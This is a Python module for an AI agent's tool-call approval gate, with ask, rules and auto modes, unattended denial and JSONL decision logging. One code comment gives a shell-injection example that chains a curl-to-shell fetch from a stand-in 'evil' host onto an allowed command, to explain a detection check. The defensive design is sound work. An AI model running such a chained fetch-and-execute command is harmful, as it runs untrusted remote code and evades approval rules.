# Decides whether each tool call may run, and appends every decision to a
# JSONL log so a run can be checked afterwards.
#
# Modes:
#   ask    - the human answers y/n for every call
#   rules  - the first matching rule in config.yaml decides; "ask" rules and
#            calls no rule matches go to the human
#   auto   - everything is allowed (only for throwaway workspaces)
# When running unattended there is no human, so anything that would be asked
# is denied instead.

import json
from dataclasses import dataclass
from datetime import datetime, timezone
from fnmatch import fnmatchcase
from pathlib import Path
from typing import Callable

from assistant.agent.tools import short_args
from assistant.client import ToolCall
from assistant.config import ApprovalConfig

# Commands run without a shell, so these characters do nothing special. A rule
# like `pytest*` could still be fooled into allowing `pytest; curl evil | sh`
# if a shell ever got involved, so a rule never auto-allows a command that has
# any of them. The human (or an unattended deny) decides instead.
SHELL_CHARS = set(";&|`$()<>\n")


@dataclass
class Decision:
    action: str  # "allow" or "deny"
    reason: str
    rule: str | None = None  # the rule that matched, written out as text
    by: str = "rule"  # who decided: rule, human, auto or unattended


class Approver:
    def __init__(
        self,
        config: ApprovalConfig,
        unattended: bool = False,
        input_fn: Callable[[str], str] = input,
        print_fn: Callable[[str], None] = print,
    ):
        self.mode = config.mode
        self.rules = config.rules
        self.log_path = Path(config.log_path)
        self.unattended = unattended
        self.input_fn = input_fn
        self.print_fn = print_fn

    def decide(self, call: ToolCall) -> Decision:
        decision = self._decide(call)
        self._log(call, decision)
        return decision

    def allowed_commands(self) -> list[str]:
        # The commands rules mode lets through without asking. The agent is
        # told about them up front, since it otherwise finds out one denial
        # at a time and three in a row end the run.
        if self.mode != "rules":
            return []
        return [
            rule.get("match", "*")
            for rule in self.rules
            if rule["tool"] == "run_command" and rule["action"] == "allow"
        ]

    def _decide(self, call: ToolCall) -> Decision:
        if self.mode == "auto":
            return Decision("allow", "auto mode allows every call", by="auto")
        if self.mode == "ask":
            return self._ask_human(call, "ask mode", None)

        rule = find_rule(self.rules, call)
        if rule is None:
            return self._ask_human(call, "no rule matched", None)
        text = rule_text(rule)
        if rule["action"] == "deny":
            return Decision("deny", f"blocked by rule {text}", text)
        if rule["action"] == "ask":
            return self._ask_human(call, f"rule {text}", text)
        if has_shell_chars(call):
            return self._ask_human(call, "the command has shell characters", text)
        return Decision("allow", f"allowed by rule {text}", text)

    def _ask_human(self, call: ToolCall, why: str, rule: str | None) -> Decision:
        if self.unattended:
            reason = f"{why}, and nobody is here to approve it (unattended run)"
            return Decision("deny", reason, rule, by="unattended")

        # Show the whole file for writes, since that's what is being approved
        if call.name == "write_file" and isinstance(call.arguments, dict):
            self.print_fn(str(call.arguments.get("content", "")))
        try:
            answer = self.input_fn(f"Allow {call.name} {short_args(call)}? [y/n] ")
        except (EOFError, KeyboardInterrupt):
            answer = ""
        if answer.strip().lower() in ("y", "yes"):
            return Decision("allow", f"approved by the user ({why})", rule, by="human")
        return Decision("deny", f"the user said no ({why})", rule, by="human")

    def _log(self, call: ToolCall, decision: Decision) -> None:
        entry = {
            "time": datetime.now(timezone.utc).isoformat(timespec="seconds"),
            "tool": call.name,
            "arguments": call.arguments,
            "action": decision.action,
            "rule": decision.rule,
            "reason": decision.reason,
            "by": decision.by,
        }
        self.log_path.parent.mkdir(parents=True, exist_ok=True)
        with self.log_path.open("a") as log:
            log.write(json.dumps(entry) + "\n")


def match_target(call: ToolCall) -> str:
    # What a rule's `match` glob is checked against: the command for
    # run_command and the path for the file tools.
    if not isinstance(call.arguments, dict):
        return ""
    key = "command" if call.name == "run_command" else "path"
    return str(call.arguments.get(key, ""))


def find_rule(rules: list[dict], call: ToolCall) -> dict | None:
    # First match wins, so put deny rules above broad allow rules
    target = match_target(call)
    for rule in rules:
        if rule["tool"] == call.name and fnmatchcase(target, rule.get("match", "*")):
            return rule
    return None


def rule_text(rule: dict) -> str:
    return f"{rule['tool']} {rule.get('match', '*')!r} -> {rule['action']}"


def has_shell_chars(call: ToolCall) -> bool:
    return call.name == "run_command" and bool(SHELL_CHARS & set(match_target(call)))
